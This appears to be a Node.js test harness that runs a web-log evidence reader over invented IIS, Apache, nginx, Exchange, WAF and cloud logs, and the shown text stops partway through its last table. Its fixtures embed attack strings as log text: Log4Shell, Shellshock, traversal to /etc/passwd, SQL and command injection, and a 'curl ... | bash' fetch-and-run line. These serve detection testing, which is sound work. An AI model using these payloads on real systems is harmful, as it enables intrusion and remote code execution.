// Runs docs/evidence/weblog.js in Node on made-up web server logs and prints what it read, as JSON.
// tests/test_evidence_weblog.py reads it. Every name and address here is made up, and an attack is only its text in a log.
// Usage: node evidence_weblog.js <repo> formats   every layout, and files that are not web logs
//        node evidence_weblog.js <repo> signs     each kind of event, and ordinary traffic that must give none
//        node evidence_weblog.js <repo> sent      an error log that keeps everything visitors sent
//        node evidence_weblog.js <repo> more    HAProxy, JSON and ModSecurity's audit log, and mine()
//        node evidence_weblog.js <repo> front   what stands in front of a web server
//        node evidence_weblog.js <repo> look      the log viewer
//        node evidence_weblog.js <repo> damaged   cut short, scrambled and hostile files, and pieces of every size
//        node evidence_weblog.js <repo> large     60 MB logs
const path = require("path");
const [root, what] = process.argv.slice(2);
if (+process.versions.node.split(".")[0] < 20) process.exit(3);
global.window = {};
require(path.resolve(root, "docs", "evidence", "weblog.js"));
require(path.resolve(root, "docs", "evidence", "weblog.make.js"));
// As the worker gets them: from their text alone.
const R = new Function("return (" + window.TRAWL_READERS.weblog.toString() + ")()")();
const M = new Function("return (" + window.TRAWL_MAKERS.weblog.toString() + ")()")();

const S = "S3CR3T-NEVER-SHOWN", T = Date.parse("2026-03-07T03:12:00Z") / 1000, enc = new TextEncoder();
const place = (name, folder) => ({ path: "C/" + (folder || "").replace(/\\/g, "/") + "/" + name, folder: folder || "", name, size: 0, user: "", created: 0, modified: 0 });
const IIS = place("u_ex260307.log", "inetpub\\logs\\LogFiles\\W3SVC1"), APACHE = place("access.log", "Apache24\\logs");
const file = (...lines) => enc.encode(lines.join("\r\n") + "\r\n");
const OUT = "203.0.113.66", OUT2 = "198.51.100.23";

const HEAD = ["#Software: Microsoft Internet Information Services 10.0", "#Version: 1.0", "#Date: 2026-03-07 00:00:01"];
const W3C = "#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Referer) sc-status sc-substatus sc-win32-status time-taken";
const row = (time, stem, status, more) => `2026-03-07 ${time} 10.0.0.5 GET ${stem} - 443 - 192.0.2.7 Mozilla/5.0+(Windows+NT+10.0) - ${status} 0 0 31${more || ""}`;
const PROXY = "DateTime,RequestId,Protocol,UrlHost,UrlStem,AuthenticationType,IsAuthenticated,AuthenticatedUser,AnchorMailbox,UserAgent,ClientIpAddress,ServerHostName,HttpStatus,BackEndStatus,Method,BackEndCookie,RequestBytes,ResponseBytes,GenericInfo,UrlQuery";
const proxy = (time, stem, who, anchor, cookie) => `2026-03-07T${time}.123Z,0a1b,Ecp,mail.example.com,${stem},FBA,${who ? "true" : "false"},${who},${anchor},"Mozilla/5.0 (Windows, test)",${OUT},EX01,200,200,POST,${cookie},900,1200,"a=1;""b""",?x=1`;

const FORMATS = {
  iis: [IIS, M.iis({ quiet: 300, requests: [{ t: "03:12:00", ip: OUT, page: "/a.aspx", query: "x=1", sent: 1234, took: 56, user: "EXAMPLE\\s.sample" }] })],
  iisChange: [IIS, M.iis({ quiet: 300, change: { t: T, fields: "date time c-ip cs-method cs-uri-stem sc-status X-Example".split(" ") }, requests: [{ t: "03:11:59", ip: OUT, page: "/before.aspx", status: 200, sent: 77 }, { t: "03:12:00", ip: OUT, page: "/after.aspx", status: 404, "X-Example": "kept" }] })],
  iisNoTop: [IIS, file("7.0+(Windows) - 200 0 0 3", row("03:12:00", "/a.aspx", 200), row("03:12:05", "/b.aspx", 404), row("03:12:09", "/c.aspx", 200))],
  iisDateAbove: [IIS, file(...HEAD, "#Fields: time c-ip cs-method cs-uri-stem sc-status", "03:12:00 192.0.2.7 GET /a.asp 200", "#Date: 2026-03-08 00:00:00", "#Fields: time c-ip cs-method cs-uri-stem sc-status", "03:12:00 192.0.2.7 GET /a.asp 404")],
  iisForwarded: [IIS, file(...HEAD, W3C + " X-Forwarded-For", row("03:12:00", "/a.aspx", 200, " 203.0.113.9,+10.0.0.4").replace("192.0.2.7", "10.0.0.4"), row("03:12:01", "/a.aspx", 200, " -").replace("192.0.2.7", "10.0.0.4"))],
  native: [place("in260307.log", "inetpub\\logs\\LogFiles\\W3SVC1"), file("192.0.2.7, -, 3/7/2026, 3:12:00, W3SVC1, WEB01, 10.0.0.5, 4502, 163, 3223, 200, 0, GET, /logo.gif, -,", "192.0.2.7, EXAMPLE\\s.sample, 03/07/26, 03:12:10, W3SVC1, WEB01, 10.0.0.5, 60, 163, 900, 404, 2, POST, /a, b.asp, x=1,")],
  ncsaIis: [place("nc260307.log", "inetpub\\logs\\LogFiles\\W3SVC1"), file("192.0.2.7 - EXAMPLE\\s.sample [07/Mar/2026:04:12:00 +0100] \"GET /a.dll?x=1 HTTP/1.0\" 200 3401")],
  httperr: [place("httperr1.log", "Windows\\System32\\LogFiles\\HTTPERR"), file("#Software: Microsoft HTTP API 2.0", "#Version: 1.0", "#Date: 2026-03-07 03:12:00", "#Fields: date time c-ip c-port s-ip s-port cs-version cs-method cs-uri streamid sc-status s-siteid s-reason s-queuename",
    `2026-03-07 03:12:00 ${OUT} 50123 10.0.0.5 443 - - - - - - Timer_ConnectionIdle -`, `2026-03-07 03:12:04 ${OUT} 50124 10.0.0.5 443 HTTP/1.1 GET /a%20b?x=1 - 400 - URL -`)],
  combined: [APACHE, M.apache({ quiet: 300, zone: "+0100", requests: [{ t: "03:12:00", ip: OUT, page: "/a.php", query: "x=1", sent: 1234, user: "s.sample", referer: "https://www.example.com/", ua: 'A "quoted" name' }] })],
  common: [APACHE, M.apache({ quiet: 300, zone: "-0730", layout: "common", requests: [{ t: "03:12:00", ip: OUT, page: "/a.php", sent: 1234 }] })],
  vhost: [place("other_vhosts_access.log", "Apache24\\logs"), M.apache({ quiet: 300, layout: "vhost", requests: [{ t: "03:12:00", ip: OUT, page: "/a.php", sent: 1234 }] })],
  nginx: [place("access.log", "nginx\\logs"), file(`2001:db8::7 - - [07/Mar/2026:03:12:00 +0000] "GET / HTTP/2.0" 200 612 "-" "curl/8.5.0"`, `10.0.0.4 - - [07/Mar/2026:03:12:01 +0000] "GET / HTTP/1.1" 200 612 "-" "curl/8.5.0" "${OUT}"`,
    `${OUT} - - [07/Mar/2026:03:12:02 +0000] "\\x16\\x03\\x01" 400 157 "-" "-"`, `${OUT} - - [07/Mar/2026:03:12:03 +0000] "-" 408 0 "-" "-"`)],
  tomcat: [place("localhost_access_log.2026-03-07.txt", "Tomcat 10.1\\logs"), file(`192.0.2.7 - - [07/Mar/2026:03:12:00 +0000] "GET /app/index.jsp HTTP/1.1" 200 11250`, `192.0.2.7 - tomcat [07/Mar/2026:03:12:01 +0000] "GET /manager/html HTTP/1.1" 401 -`)],
  apacheError: [place("error.log", "Apache24\\logs"), file(`[Sat Mar 07 03:12:00.902022 2026] [core:error] [pid 100:tid 200] [client ${OUT}:50123] AH00126: Invalid URI in request GET /cgi-bin/.%2e/.%2e/.%2e/etc/passwd HTTP/1.1`, `[Sat Mar 07 03:12:05 2026] [error] [client ${OUT2}] File does not exist: C:/web/old`, "    at a line below", `[Sat Mar  7 03:12:09.1 2026] [mpm_winnt:notice] [pid 100:tid 200] AH00354: Child: Starting 150 worker threads.`, `[Sat Mar 07 03:12:10 2026] [core:info] [pid 1] [client 2001:db8::7:50123] example, password=${S}`)],
  nginxError: [place("error.log", "nginx\\logs"), file(`2026/03/07 03:12:00 [error] 100#200: *5 CreateFile() "C:\\nginx/html/x" failed (2: The system cannot find the file specified), client: ${OUT}, server: www.example.com, request: "GET /x?a=1 HTTP/1.1", host: "www.example.com"`, "2026/03/07 03:12:01 [notice] 100#200: signal process started")],
  exchange: [place("HttpProxy_2026030703-1.LOG", "Program Files\\Microsoft\\Exchange Server\\V15\\Logging\\HttpProxy\\Ecp"), file(PROXY, "#Software: Microsoft Exchange Server", "#Version: 15.02.1118.007", "#Log-type: HttpProxy Logs", "#Date: 2026-03-07T03:00:00.000Z", "#Fields: " + PROXY,
    proxy("03:12:00", "/ecp/default.aspx", "EXAMPLE\\s.sample", "Sid~S-1-5-21-1-2-3-1001", ""), proxy("03:12:05", "/ecp/y.js", "", "ServerInfo~a]@ex01.example.com:444/autodiscover/x?#", `Server~${S}`))],
  ecp: [place("ECPServer20260307-1.LOG", "Program Files\\Microsoft\\Exchange Server\\V15\\Logging\\ECP\\Server"), file("#Software: Microsoft Exchange Server", "#Log-type: ECP Server Log", "#Fields: TimeStamp,ServerName,EventId,EventData", "2026-03-07T03:12:00.000Z,EX01,ECP.Request,S:TIME=15", `2026-03-07T03:12:01.000Z,EX01,ECP.Request,"S:CMD=Set-OabVirtualDirectory.ExternalUrl='http://f/<script language=""x"">'"`)],
};
const wide = (b) => new Uint8Array(Buffer.from("\ufeff" + new TextDecoder().decode(b), "utf16le"));
const OTHER = {
  empty: [IIS, new Uint8Array(0)], zeros: [IIS, new Uint8Array(5000)], binary: [IIS, Uint8Array.from({ length: 5000 }, (_, i) => (i * 7919) % 256)], words: [APACHE, file("These are only words.", "And a few more [of them] here.")],
  ftp: [place("u_ex260307.log", "inetpub\\logs\\LogFiles\\FTPSVC2"), file(...HEAD, "#Fields: date time c-ip cs-username s-ip s-port cs-method cs-uri-stem sc-status", "2026-03-07 03:12:00 192.0.2.7 - 10.0.0.5 21 USER s.sample 331")],
  ftpAnywhere: [place("log.txt"), file(...HEAD, "#Fields: date time c-ip cs-method cs-uri-stem sc-status", "2026-03-07 03:12:00 192.0.2.7 USER s.sample 331")],
  firewall: [place("pfirewall.log"), file("#Version: 1.5", "#Fields: date time action protocol src-ip dst-ip src-port dst-port", "2026-03-07 03:12:00 DROP TCP 192.0.2.7 10.0.0.5 50000 443")],
  tracking: [place("MSGTRK2026030703-1.LOG"), file("#Software: Microsoft Exchange Server", "#Log-type: Message Tracking Log", "#Fields: date-time,client-ip,client-hostname", "2026-03-07T03:12:00.000Z,10.0.0.5,EX01")],
  policy: [place("IN260307.log", "Windows\\System32\\LogFiles"), file('"NPS01","IAS",03/07/2026,03:12:00,1,"EXAMPLE\\s.sample",,"192.0.2.7",,,,"10.0.0.5"')],
  json: [APACHE, file('{"a": 1, "b": [1, 2, 3]}')], csv: [place("access.csv"), file("name,size", "a,1")],
};

// Each attack as text in a log, and the sign it is. One request each, answered as given.
const ATTACKS = [
  ["log4shell", { page: "/", ua: "${jndi:ldap://192.0.2.1/a}" }], ["log4shell", { page: "/a.php", query: "x=%24%7Bjndi%3Aldap%3A%2F%2F192.0.2.1%2Fa%7D" }], ["log4shell", { page: "/", referer: "${${lower:j}ndi:dns://192.0.2.1/a}" }],
  ["shellshock", { page: "/cgi-bin/a.cgi", ua: "() { :;}; echo test" }],
  ["proxyshell", { page: "/autodiscover/autodiscover.json", query: "@a.example.com/mapi/nspi/?&Email=autodiscover/autodiscover.json%3F@a.example.com" }], ["proxyshell", { method: "POST", page: "/autodiscover/autodiscover.json", query: `@a.example.com/powershell/?X-Rps-CAT=${S}` }],
  ["proxylogon", { method: "POST", page: "/ecp/y.js", ok: true }], ["proxylogon", { method: "POST", page: "/owa/auth/Current/themes/resources/logon.css" }],
  ["toolshell", { method: "POST", page: "/_layouts/15/ToolPane.aspx", query: "DisplayMode=Edit&a=/ToolPane.aspx", referer: "/_layouts/SignOut.aspx" }],
  ["viewstate", { page: "/a.aspx", query: "__VIEWSTATE=%2FwEyAAAA" }], ["viewstate-tool", { method: "POST", page: "/a.aspx", referer: "https://www.example.com/a.aspx", ua: "Mozilla/5.0 (Windows NT 10.0) Mozilla/5.0 (test)" }], ["edge", { page: "/moveitisapi/moveitisapi.dll", query: "action=m2" }], ["router", { page: "/shell", query: "cd+/tmp" }], ["php-cgi", { method: "POST", page: "/index.php", query: "%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input" }], ["upload", { method: "PUT", page: "/a.jsp", status: 201 }], ["upload", { method: "PUT", page: "/b.jsp/", status: 201 }], ["upload", { method: "PUT", page: "/remote.php/dav/files/sam/x.php", status: 201 }], ["upload", { method: "MOVE", page: "/files/x.asp;.jpg", status: 201 }],
  ["struts", { page: "/a.action", query: "redirect:${%23a}" }], ["php-app", { method: "POST", page: "/a/", query: "q=user/password&name%5B%23post_render%5D%5B%5D=x&name%5B%23markup%5D=y" }], ["php-app", { method: "POST", page: "/a/", query: "q=file/ajax/name/%23value/form-x" }], ["php-app", { method: "POST", page: "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", status: 500 }], ["edge", { page: "/tmui/login.jsp/..;/tmui/locallb/a.jsp", status: 500 }], ["router", { page: "/boaform/admin/formLogin" }],
  ["traversal", { page: "/cgi-bin/.%2e/.%2e/.%2e/a" }], ["traversal", { page: "/a.php", query: "file=../../../../etc/passwd" }], ["traversal", { page: "/a%252e%252e%252fb" }], ["traversal", { page: "/a.php", query: "page=php://filter/x" }],
  ["sql", { page: "/a.php", query: "id=1'+OR+'1'='1" }], ["sql", { page: "/a.php", query: "id=1+UNION+ALL+SELECT+NULL,NULL" }], ["sql", { page: "/a.php", query: "id=1%3BWAITFOR+DELAY+'0:0:5'" }], ["sql", { page: "/a.php", query: "id=1+and+sleep(5)" }],
  ["command", { page: "/api/run", query: "x=1%3Bcat+/tmp/a" }], ["command", { page: "/api/run", query: "a=1%3Btasklist&x=1" }], ["command", { page: "/api/run", query: "tasklist=1&cmd=tasklist" }], ["command", { page: "/ping", query: "host=192.0.2.1%26%26whoami" }], ["script", { page: "/a.php", query: "x=%3Cscript%3Ea" }],
  ["file-server", { page: "/management/CommitPage.aspx" }], ["file-server", { page: "/management/admindatabase.aspx" }], ["file-server", { method: "POST", page: "/goanywhere/lic/accept/00000000-0000-4000-8000-000000000001" }],
  ["private-files", { page: "/.env" }], ["private-files", { page: "/.git/config" }], ["private-files", { page: "/wp-config.php.bak" }],
];
// Ordinary requests that look a little like one. None may give an event.
const HARMLESS = [
  { method: "POST", page: "/a/", query: "q=file/ajax/field_image/und/0/form-x" }, { page: "/a/", query: "q=node/1%23markup&sort%5Bname%5D=asc" },
  { page: "/autodiscover/autodiscover.json", query: "Email=s.sample%40example.com&Protocol=ActiveSync" }, { page: "/search.php", query: "q=credit+union+select+account" }, { page: "/search.php", query: "q=whoami" }, { page: "/people.php", query: "name=O%27Connor+and+sons" }, { page: "/.well-known/security.txt" },
  { page: "/login.aspx", query: "ReturnUrl=..%2Fhome.aspx" }, { page: "/a.php", query: "id=5&sort=dir&cmd=login" }, { page: "/a.php", query: "note=select+a+date;+then+save" }, { method: "POST", page: "/_layouts/15/ToolPane.aspx", query: "DisplayMode=Edit", user: "EXAMPLE\\s.sample", referer: "https://www.example.com/sites/a/" },
  { page: "/style..css" }, { page: "/a/../b.css" }, { page: "/environment" }, { page: "/a.php", query: "text=100%25+sure" }, { page: "/a.php", query: "price=$%7Bamount%7D" }, { page: "/a.aspx", query: "__VIEWSTATE=%2FwEPDwUK" }, { page: "/docs/the-shell.html" }, { page: "/a.php", query: "a=1&id=2&ls=3" }, { page: "/moveitisapi/moveitisapi.dll", query: "action=capa" }, { page: "/api/list", query: "public=true" }, { page: "/search", query: "jql=project%3D'A'+and+status%3D'Open'" }, { page: "/a.php", query: "note=wait;+update+me+soon" },
  { page: "/server-status", query: "auto", ip: "127.0.0.1" }, { page: "/list", query: "%24filter=Name+eq+'x'+and+Price+lt+5" }, { page: "/a.php", query: "path=../../b" }, { page: "/shell" },
  { page: "/management/dashboard.aspx" }, { page: "/goanywhere/auth/Login.xhtml" }, { page: "/a.php", query: "t=5" },
  // A list of tasks by its number, and documents saved to a cloud storage: the script is the page before them.
  { page: "/plan/task.php", query: "tasklist=KO7vz7Bn&task=8HNjtV3m&actionID=modify" }, { page: "/a.php", query: "a=1&whoami=2" },
  { method: "PUT", page: "/remote.php/dav/files/sam/plan.docx", ip: "10.0.0.9", status: 201 }, { method: "MOVE", page: "/remote.php/dav/uploads/sam/77/.file", ip: "10.0.0.9", status: 201 },
  { method: "POST", page: "/index.php/apps/files/api/v1/files/Photos/lake.jpg", ip: "10.0.0.9", times: 3 },
];

if (what === "formats") {
  const out = { results: {}, other: {}, wide: [], secrets: [] };
  for (const [name, [where, bytes]] of Object.entries(FORMATS)) {
    const r = (out.results[name] = R.read(bytes, where));
    if (JSON.stringify(r) !== JSON.stringify(R.read(wide(bytes), where))) out.wide.push(name);
    const l = R.look(bytes, where), v = l.view({ limit: 1000 });
    if (JSON.stringify([r, v]).includes(S)) out.secrets.push(name);
    r.columns = v.columns.map((c) => c.id);
    r.rows = v.rows.filter((x) => name in { iis: 1, combined: 1, common: 1, vhost: 1 } ? x.cells[1] === OUT : true).slice(0, 5);
    r.total = v.total;
    r.filters = v.filters.map((f) => f.id);
    if (JSON.stringify(R.look(wide(bytes), where).view({ limit: 50 }).rows) !== JSON.stringify(v.rows.slice(0, 50))) out.wide.push(name + " in look");
  }
  const top = R.look(file(...HEAD, W3C), IIS).view({ q: "a" });
  out.onlyTop = [R.read(file(...HEAD, W3C), IIS).records, top.total, top.rows, top.filters];
  for (const [name, [where, bytes]] of Object.entries(OTHER)) out.other[name] = [R.read(bytes, where), R.look(bytes, where)];
  out.other.nothing = [R.read(undefined, undefined), R.read(file("a"), undefined)];
  console.log(JSON.stringify(out));
} else if (what === "more") {
  require(path.resolve(root, "docs", "evidence", "linux.js"));
  const L = new Function("return (" + window.TRAWL_READERS.linux.toString() + ")()")();
  const any = (name) => ({ ...place(name, "logs\\web01"), commands: { judge: L.judge, safe: L.safe } });
  const at = "07/Mar/2026:03:12:00 +0000";
  // A request in each of ModSecurity's two layouts of many lines.
  const serial = (id, ip, request, body, status, headers) => [`--${id}-A--`, `[${at}] Yospoq1AV2oonr8Z9ZoDTgAAAEU ${ip} 43790 10.0.0.5 80`, `--${id}-B--`, request, "Host: www.example.com", `Cookie: id=${S}`, `Authorization: Basic ${S}`, ...(headers || []), "",
    ...(body ? [`--${id}-C--`, body] : []), `--${id}-F--`, `HTTP/1.1 ${status} X`, "Content-Length: 12", `Set-Cookie: id=${S}`, "", `--${id}-H--`, `Message: Warning. [msg "Something seen"]`, "", `--${id}-Z--`, ""];
  const older = (ip, request, body, status) => ["========================================", `Request: ${ip} - - [07/Mar/2026:03:12:00 --0000] "${request}" ${status} 12`, "Handler: (null)", "----------------------------------------", request, "Host: www.example.com", `Cookie: id=${S}`, "User-Agent: curl/7.1", `Content-Length: ${body.length}`, "",
    ...(body ? [String(body.length), body, ""] : []), `HTTP/1.1 ${status} X`, "Content-Length: 12", `Set-Cookie: id=${S}`];
  const SHELL = "/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh";
  const SENT = [[OUT, `POST ${SHELL} HTTP/1.1`, "echo;id", 200], [OUT2, "POST /uploads/a.php HTTP/1.1", `cmd=whoami&password=${S}`, 200], [OUT2, "POST /login.php HTTP/1.1", `user=sam&password=${S}&next=%2Fhome`, 200],
    [OUT, "POST /tools/run.php HTTP/1.1", "c=curl+http%3A%2F%2F192.0.2.1%2Fa.sh+%7C+bash", 404], [OUT, "POST /api/notes HTTP/1.1", "text=whoami", 200], [OUT, "POST /search.php HTTP/1.1", "q=whoami", 200]];
  const j = (o) => JSON.stringify(o), when = "2026-03-07T03:12:00Z";
  const FILES = {
    serial: file(...SENT.flatMap(([ip, request, body, status], i) => serial("abcdef0" + i, ip, request, body, status))),
    older: file(...SENT.flatMap(([ip, request, body, status]) => older(ip, request, body, status))),
    haproxy: file(`Mar  7 03:12:00 lb01 haproxy[100]: ${OUT}:40000 [07/Mar/2026:03:12:00.123] front~ back/web1 0/0/1/2/13 200 512 sid=${S} - ---- 1/1/0/0/0 0/0 {www.example.com} "GET /a.php?token=${S} HTTP/1.1"`,
      "Mar  7 03:12:01 lb01 haproxy[100]: Proxy front started.", `${OUT2}:40001 [07/Mar/2026:03:12:01.000] front back/<NOSRV> -1/-1/-1/-1/0 400 0 - - CR-- 8/1/0/0/0 0/0 "<BADREQ>"`),
    nginx: file(j({ time_iso8601: "2026-03-07T04:12:00+01:00", remote_addr: "10.0.0.9", http_x_forwarded_for: OUT, request: `GET /a.php?password=${S} HTTP/1.1`, status: "200", body_bytes_sent: "512", http_user_agent: "curl/7.1", http_cookie: S }),
      j({ time_local: at, remote_addr: OUT2, request_method: "GET", request_uri: "/b", status: 404 })),
    caddy: file(j({ level: "info", ts: T + 0.5, logger: "http.log.access", msg: "handled request", request: { remote_ip: OUT, client_ip: OUT, method: "GET", host: "www.example.com", uri: "/c?x=1", headers: { "User-Agent": ["curl/7.1"], Cookie: [S], Authorization: [S] } }, size: 10, status: 200 }),
      j({ level: "info", ts: T, msg: "serving initial configuration" })),
    traefik: file(j({ ClientHost: OUT, RequestMethod: "GET", RequestPath: "/d", DownstreamStatus: 200, DownstreamContentSize: 3, StartUTC: when, "request_X-Api-Key": S, request_Authorization: S })),
    modsec2: file(j({ transaction: { time: at, remote_address: OUT }, request: { request_line: "POST /uploads/a.php HTTP/1.1", headers: { Cookie: S }, body: ["cmd=whoami"] }, response: { status: 200, headers: { "Set-Cookie": S }, body: S }, audit_data: { messages: ["Something seen"] } })),
    modsec3: file(j({ transaction: { client_ip: OUT, time_stamp: "Sat Mar  7 03:12:00 2026", request: { method: "GET", uri: "/e", headers: { Cookie: S } }, response: { http_code: 403 }, messages: [{ message: "Something seen" }] } })),
    long: file(...older(OUT, "SEARCH /" + "x".repeat(40000) + " HTTP/1.1", "", 414)),
  };
  // What each is called and where it lies must not matter.
  const out = { mine: {}, read: {}, not: {}, secrets: [], uneven: [] };
  for (const [name, bytes] of Object.entries(FILES)) {
    const r = R.read(bytes, any("thing.7")), v = R.look(bytes, any("thing.7")).view({ limit: 1000, desc: false });
    const w = R.open(any("thing.7"));
    for (let i = 0; i < bytes.length; i += 61) w.push(bytes.subarray(i, i + 61));
    if (j(w.end()) !== j(r)) out.uneven.push(name);
    if (j([r, v]).includes(S)) out.secrets.push(name);
    out.mine[name] = R.mine(bytes);
    out.read[name] = { what: r.what, records: r.records, events: r.events, notes: r.notes, columns: v.columns.map((c) => c.id), rows: v.rows, found: R.look(bytes, any("thing.7")).view({ q: "something seen" }).total };
  }
  const OTHERS = {
    squid: file(`1772853120.123    12 ${OUT} TCP_MISS/200 512 GET http://www.example.com/ - HIER_DIRECT/192.0.2.1 text/html`, `1772853121.000    10 ${OUT} TCP_HIT/200 12 GET http://www.example.com/a - NONE/- text/html`),
    squidCombined: file(`${OUT} - - [${at}] "GET http://www.example.com/ HTTP/1.1" 200 512 "-" "curl/7.1" TCP_MISS:HIER_DIRECT`),
    syslog: file("Mar  7 03:12:00 web01 sshd[100]: Accepted password for sam from 192.0.2.7 port 22 ssh2", "Mar  7 03:12:01 web01 nginx: started"),
    firewall: file("#Software: Microsoft Windows Firewall", "#Fields: date time action protocol src-ip dst-ip src-port dst-port", "2026-03-07 03:12:00 ALLOW TCP 10.0.0.1 10.0.0.2 1 2"),
    list: file("Name,Path,Size,Modified", "a.php,C:\\inetpub\\wwwroot\\a.php,12,2026-03-07 03:12:00"),
    text: file("Meeting notes.", "We agreed to move the web server next week."),
    settings: file("[main]", "listen = 80", "access_log = /var/log/nginx/access.log"),
    json: file(j({ status: "ok", time: when, client_ip: "192.0.2.7" })),
    proxy: file("#Software: SGOS", "#Fields: date time c-ip cs-method cs-uri-stem sc-status s-action", "2026-03-07 03:12:00 192.0.2.7 GET / 200 TCP_HIT"),
    binary: Uint8Array.from({ length: 4000 }, (_, i) => i % 7),
  };
  for (const [name, bytes] of Object.entries(OTHERS)) out.not[name] = R.mine(bytes);
  console.log(JSON.stringify(out));
} else if (what === "front") {
  // One request in each layout of what stands in front of a web server. a: { ip, method, page, query, status, refused }.
  const j = (o) => JSON.stringify(o), when = "2026-03-07T03:12:00Z", clf = "07/Mar/2026:03:12:00 +0000", UA = "Mozilla/5.0 (Windows NT 10.0)", q = (a) => (a.query ? "?" + a.query : "");
  const CF = "date time x-edge-location sc-bytes c-ip cs-method cs(Host) cs-uri-stem sc-status cs(Referer) cs(User-Agent) cs-uri-query cs(Cookie) x-edge-result-type time-taken x-edge-detailed-result-type x-forwarded-for";
  const AZ = "/SUBSCRIPTIONS/00000000-0000-4000-8000-000000000001/RESOURCEGROUPS/WEB/PROVIDERS/MICROSOFT.NETWORK/APPLICATIONGATEWAYS/GW";
  const azure = (category, properties) => j({ time: when, resourceId: AZ, category, properties });
  const haAt = "07/Mar/2026:03:12:00.123";
  const LAYOUTS = {
    cloudfront: (a) => ["2026-03-07", "03:12:00", "LHR50-C1", "512", a.ip, a.method, "d111.cloudfront.net", a.page, a.refused ? "403" : a.status, "-", UA.replace(/ /g, "%20"), a.query || "-", "id=" + S, a.refused ? "Error" : "Miss", "0.250", a.refused ? "ClientGeoBlocked" : "Miss", "-"].join("\t"),
    cloudfrontJson: (a) => j({ date: "2026-03-07", time: "03:12:00", "x-edge-location": "LHR50-C1", "sc-bytes": "512", "c-ip": a.ip, "cs-method": a.method, "cs-uri-stem": a.page, "cs-uri-query": a.query || "-", "sc-status": String(a.refused ? 403 : a.status), "cs(User-Agent)": UA.replace(/ /g, "%20"), "cs(Cookie)": "id=" + S, "time-taken": "0.250", "x-edge-result-type": a.refused ? "Error" : "Miss", "x-edge-detailed-result-type": a.refused ? "InvalidRequestBlocked" : "Miss" }),
    alb: (a) => `https 2026-03-07T03:12:00.186641Z app/web-lb/50dc6c495c0c9188 ${a.ip}:51000 ${a.refused ? "-" : "10.0.0.5:80"} 0.001 0.249 0.000 ${a.refused ? 403 : a.status} ${a.refused ? "-" : a.status} 100 512 "${a.method} https://www.example.com:443${a.page}${q(a)} HTTP/1.1" "${UA}" ECDHE-RSA-AES128-GCM-SHA256 TLSv1.2 arn:aws:elasticloadbalancing:eu-west-2:000000000000:targetgroup/web/73e2 "Root=1-1" "www.example.com" "-" 0 2026-03-07T03:11:59.000000Z "${a.refused ? "waf" : "waf,forward"}" "-" "-" "10.0.0.5:80" "200" "-" "-"`,
    classic: (a) => `2026-03-07T03:12:00.945958Z web-lb ${a.ip}:2817 ${a.refused ? "-" : "10.0.0.1:80"} 0.000073 0.001048 0.000057 ${a.refused ? 403 : a.status} ${a.refused ? "-" : a.status} 0 512 "${a.method} http://www.example.com:80${a.page}${q(a)} HTTP/1.1" "${UA}" - -`,
    s3: (a) => `${"a1".repeat(32)} files-example [${clf}] ${a.ip} - 3E57427F3EXAMPLE REST.GET.OBJECT key "${a.method} /files-example${a.page}${q(a)} HTTP/1.1" ${a.refused ? "403 AccessDenied" : a.status + " -"} 512 512 250 30 "-" "${UA}" - hostid SigV4 ECDHE-RSA-AES128-GCM-SHA256 AuthHeader files-example.s3.eu-west-2.amazonaws.com TLSv1.2`,
    apigateway: (a) => j({ requestId: "r1", ip: a.ip, requestTime: clf, httpMethod: a.method, path: "/prod" + a.page, resourcePath: "/{proxy+}", status: String(a.refused ? 403 : a.status), protocol: "HTTP/1.1", responseLength: "512", ...(a.refused ? { wafResponseCode: "WAF_BLOCK" } : {}) }),
    awswaf: (a) => j({ timestamp: (T) * 1000, formatVersion: 1, webaclId: "arn:aws:wafv2:eu-west-2:000000000000:regional/webacl/web/1", terminatingRuleId: a.refused ? "block-bad" : "Default_Action", action: a.refused ? "BLOCK" : "ALLOW", httpRequest: { clientIp: a.ip, country: "GB", headers: [{ name: "Host", value: "www.example.com" }, { name: "User-Agent", value: UA }, { name: "Cookie", value: "id=" + S }, { name: "Authorization", value: "Basic " + S }], uri: a.page, args: a.query || "", httpMethod: a.method }, terminatingRuleMatchDetails: [{ matchedData: [S] }] }),
    cloudflare: (a) => j({ ClientIP: a.ip, ClientRequestHost: "www.example.com", ClientRequestMethod: a.method, ClientRequestURI: a.page + q(a), EdgeResponseStatus: a.refused ? 403 : a.status, EdgeResponseBytes: 512, EdgeStartTimestamp: T * 1e9, ClientRequestUserAgent: UA, SecurityAction: a.refused ? "block" : "", Cookies: { id: S } }),
    cloudflareFirewall: (a) => j({ Action: a.refused ? "managed_challenge" : "log", ClientIP: a.ip, ClientRequestHost: "www.example.com", ClientRequestMethod: a.method, ClientRequestPath: a.page, ClientRequestQuery: q(a), ClientRequestUserAgent: UA, Datetime: when, EdgeResponseStatus: a.refused ? 403 : a.status, MatchIndex: 0, RayID: "1", RuleID: "r1", Source: "firewallManaged" }),
    agw: (a) => azure("ApplicationGatewayAccessLog", { clientIP: a.ip, httpMethod: a.method, requestUri: a.page, requestQuery: a.query || "", userAgent: UA, httpStatus: a.refused ? 403 : a.status, sentBytes: 512, timeTaken: 1 }),
    agwWaf: (a) => azure("ApplicationGatewayFirewallLog", { clientIp: a.ip, requestUri: a.page + q(a), ruleId: "949110", message: "Inbound score exceeded", action: a.refused ? "Blocked" : "Detected", details: { data: "Cookie: " + S } }),
    afd: (a) => azure("FrontDoorAccessLog", { clientIp: a.ip, httpMethod: a.method, requestUri: "https://www.example.com:443" + a.page + q(a), httpStatusCode: String(a.refused ? 403 : a.status), responseBytes: "512", timeTaken: "0.250", userAgent: UA, errorInfo: a.refused ? "RestrictedIP" : "NoError" }),
    afdWaf: (a) => azure("FrontDoorWebApplicationFirewallLog", { clientIP: a.ip, requestUri: "https://www.example.com:443" + a.page + q(a), ruleName: "rule1", action: a.refused ? "Block" : "Log", details: { matches: [{ matchVariableValue: S }] } }),
    appservice: (a) => azure("AppServiceHTTPLogs", { CIp: a.ip, CsMethod: a.method, CsHost: "www.example.com", CsUriStem: a.page, CsUriQuery: a.query || "", ScStatus: a.refused ? 403 : a.status, ScBytes: 512, TimeTaken: 250, UserAgent: UA, Cookie: "id=" + S }),
